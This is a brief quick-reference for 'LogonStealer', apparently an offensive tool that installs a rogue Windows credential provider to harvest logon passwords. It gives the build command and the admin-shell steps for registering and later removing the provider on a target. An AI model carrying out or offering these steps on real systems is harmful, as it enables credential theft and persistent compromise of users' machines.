# LogonStealer — syntax quickref

Priv: 🔴 admin (to register the COM provider) · Persistence/harvest, not initial escalation. See `README.md` for the hook technique + deployment steps.

```sh
./build-kali.sh            # or: msbuild /p:Configuration=Release
```

```cmd
:: On target (admin shell)
notepad registerCP.bat     :: edit DLL path first
registerCP.bat             :: install
:: ...  signout/restart ...
unregisterCP.cmd           :: remove when done
```
